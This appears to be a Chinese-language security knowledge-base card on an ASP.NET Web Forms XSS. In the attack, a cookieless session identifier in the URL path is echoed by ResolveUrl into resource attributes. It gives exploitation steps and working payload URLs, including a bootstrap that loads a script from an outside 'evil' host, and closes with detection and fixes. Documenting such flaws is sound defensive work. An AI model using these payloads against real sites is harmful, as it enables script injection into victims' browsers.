---
id: web-generic-xss-aspnet-cookieless-session-id-resolveurl-path-injection
title: ASP.NET 无 Cookie 会话标识符路径注入 XSS：ResolveUrl 把 (A(...))/(S(...)) 段拼进资源 URL 触发属性逃逸
type: scenario
domain: web
path: web/generic/xss
technique: aspnet-cookieless-session-id-resolveurl-path-injection
tags:
- xss
- aspnet
- resolveurl
- cookieless
- path-injection
- attribute-breakout
- iis
cve: []
severity: high
confidence: high
status: verified
created: '2026-12-13'
updated: '2026-12-14'
verification:
  verified_by: V1201
  verified_at: '2026-12-14T01:02:27+08:00'
  notes: 已对照原文与7张截图核对：web.config cookieless=UseCookies下(A(ABCD))仍被拼入ResolveUrl输出、最小payload弹1、完整payload弹M09ic!!!、runat=server控件不复现等均与截图一致；dedup无同链卡；无比赛名与source字段；原文仅给出测试环境.NET版本，未设置affected_versions。
url: /docs/web/generic/xss/web-generic-xss-aspnet-cookieless-session-id-resolveurl-path-injection/
draft: false
kb_aliases:
- ASP.NET cookieless XSS
- (A(...)) 路径注入 XSS
- ResolveUrl 路径拼接 XSS
- 无 Cookie 会话标识符注入
- cookieless identifier path injection
---

## 一句话结论

ASP.NET（.NET Framework）为兼容无 Cookie 浏览器保留的 cookieless 会话标识符 `(A(?))`/`(S(?))`/`(F(?))` 可出现在请求 URL 路径的任意段并被接受；当页面用 `Control.ResolveUrl("~/...")` 解析 `~` 根路径时，标识符内容会被原样拼进解析出的资源 URL。攻击者在标识符里放入 `"` 与 `onerror=` 即可逃逸 `src="..."` 属性，在任意使用 ResolveUrl 输出资源路径的端点触发 XSS，无需该端点本身有反射点。

## 原理

- **cookieless 标识符**：ASP.NET 1.x/2.x 起支持把会话/匿名/表单认证标识放进 URL，形式为 `(S(sessionid))`、`(A(anonymousid))`、`(F(ticket))`，如 `http://host/(S(lit3py55t21z5v55vlm25s55))/orderform.aspx`。即使 web.config 把 `sessionState cookieless` 设为 `UseCookies`（现代默认 AutoDetect 走 Cookie），携带标识符的请求依然被正常处理、不报错。
- **ResolveUrl 的拼接行为**：`ResolveUrl("~/Script.js")` 把 `~` 解析为应用程序根路径；当请求路径含有 cookieless 标识符时，解析结果会带上该标识符段，例如访问 `/A/B/C/(A(ABCD))/default.aspx` 时输出 `/(A(ABCD))/Script.js`。标识符位置灵活：`/(A(ABCD))/A/B/C/default.aspx` 与 `/A/B/C/(A(ABCD))/default.aspx` 效果相同。
- **攻击者控制标识符内容**：标识符字符串来自 URL 路径，字符限制只来自 IIS/ASP.NET 的路径校验。实测 fuzz：0x00-0x1F 返回 400；`% & ) * + / : < > ? \` 被拒；而双引号 `"`、反引号、字母数字等可用——双引号足以逃逸 `src="<%= ResolveUrl("~/x.js") %>"` 的属性上下文。
- **最小 PoC 为什么成立**：`(A(%22onerror=%22alert`1`%22))` 被拼进 `src` 后得到 `<script src="/(A("onerror="alert`1`"))/Script.js"></script>`，`"` 闭合 src 属性、`onerror=` 注入新属性，资源加载失败即执行 JS。
- **完整利用为什么需要额外技巧**：标识符可用字符里没有 `)`、`/`、`+`、`:`，无法直接写函数调用、URL 与字符串拼接；且标识符有长度限制，所以完整 payload 用反引号标签模板/`String.fromCharCode` 等技巧（见关联卡）构造一个 bootstrap，创建 `script` 元素从外部主机加载真正的 XSS 脚本。
- **影响面**：`script src`、`link href`、`img src`、`a href`（用 onmouseover/onclick，因为 a 无 onerror）等所有经 ResolveUrl 输出的标签都可触发；而 `runat="server"` 的 HTML 控件与 Web 控件（如 `asp:Image`）解析 `~` 时会省略 cookieless 段，不受影响。

## 触发条件

- 目标为 ASP.NET Web Forms / .NET Framework（原文在 4.0.30319 与 4.8 实测；ASP.NET Core 已弃用 aspx/ResolveUrl，原文测试 Mono 不复现）。
- 页面用 `ResolveUrl("~/...")`（或等价地把 `~` 解析为应用根路径）输出 `script/link/img/a` 等标签的资源 URL。
- 请求可携带 `(A(...))`/`(S(...))`/`(F(...))` 路径段（默认配置即可，无需开启 cookieless）。
- 浏览器允许执行（2019 年 Chrome 需关闭 XSS Auditor；现代 Chrome 已移除 Auditor）。

## 利用步骤

1. 找任意用 `<%= ResolveUrl("~/...") %>` 输出资源路径的页面，例如 `<script src="<%= ResolveUrl("~/Script.js") %>">`。
2. 验证标识符被拼入：访问 `http://host/(A(ABCD))/path/page.aspx`，查看源码中资源 URL 变为 `/(A(ABCD))/Script.js`。
3. 验证最小 XSS：访问 `http://host/path/(A(%22onerror=%22alert`1`%22))/page.aspx`，资源 404 时触发 `onerror` 弹窗。
4. 构造完整 payload：在标识符内用反引号标签模板创建 `script`、设置 `src` 指向攻击者 VPS 上的 JS（`String.fromCharCode`47`` 造 `/`），挂到 head，并用 `new Function` + `location.hash` 执行 hash 中的真正载荷（绕过 `)`、`+`、`/`、`:` 限制与长度限制）。
5. 诱导受害者访问构造好的 URL，或把该 URL 用于其他利用链（CSRF/钓鱼跳板）。

## PoC

```text
# 1) 确认 ResolveUrl 带上标识符
http://host/(A(ABCD))/path/page.aspx
# 源码：<script src="/(A(ABCD))/Script.js"></script>

# 2) 最小 XSS（属性逃逸）
http://host/path/(A(%22onerror=%22alert`1`%22))/page.aspx
# 源码：<script src="/(A("onerror="alert`1`"))/Script.js"></script>

# 3) 完整 payload：外链脚本 + hash 载荷
http://host/path/(A(%22onerror=%22js=document.createElement`script`;js.src=`${String.fromCharCode`47`}${String.fromCharCode`47`}evil${String.fromCharCode`47`}xss.js`;headEl=document.getElementsByTagName`head`[0];new%20Function`X${document.location.hash.substr`1`}X`%22))/page.aspx#headEl.appendChild(js)
# 外部 xss.js：alert(document.domain)
```

说明：`%60` 为反引号；payload 取自原文实测（Firefox/Edge/Chrome，Chrome 需关 XSS Auditor），未在本机复跑。

## 变体与关联

- [[web-generic-xss-tagged-template-blacklist-bypass]]：本卡完整 payload 依赖的反引号/标签模板字符绕过技巧（无括号调用、fromCharCode 造字符、Function 载体），已由该既有卡覆盖。
- [[web-generic-xss-anchor-cms-current-url-sanitize-path]]：另一类「URL 路径进入页面」的 XSS 触发面。
- 变体：`(S(...))`、`(F(...))` 标识符与 `(A(...))` 等价可用；标识符可放在路径任意段；`link href` 可用 `onload`/样式注入、`img src` 用 `onerror`、`a href` 用 `onmouseover`。
- 边界：ASP.NET Core、Mono 未复现；`runat=server` 控件与 Web 控件不受影响；标识符禁用 `)`、`/`、`+`、`:`、`<`、`>`、`?`、`\`、`%`、`&`、`*`，完整利用需字符绕过技巧。

## 检测与防御

- **修复**：不要把 `~` 解析结果直接输出到 HTML 属性；输出前做 HTML 属性编码；升级/迁移到不再支持 cookieless 标识符的栈（ASP.NET Core）。
- **WAF/网关**：拒绝或剥离路径中的 `(A(`/`(S(`/`(F(` 段；对路径中出现双引号、反引号、`onerror` 等特征告警。
- **检测**：访问日志出现形如 `/(A(%22`、`(S(` 的路径段；响应中出现 `src="/(A("` 之类的拼接痕迹；同一 IP 对任意页面构造标识符路径的探测。
- **浏览器侧**：保持现代浏览器（XSS Auditor 已移除，但反射型过滤本就非可靠防线），部署 CSP 限制内联事件与外部脚本域。
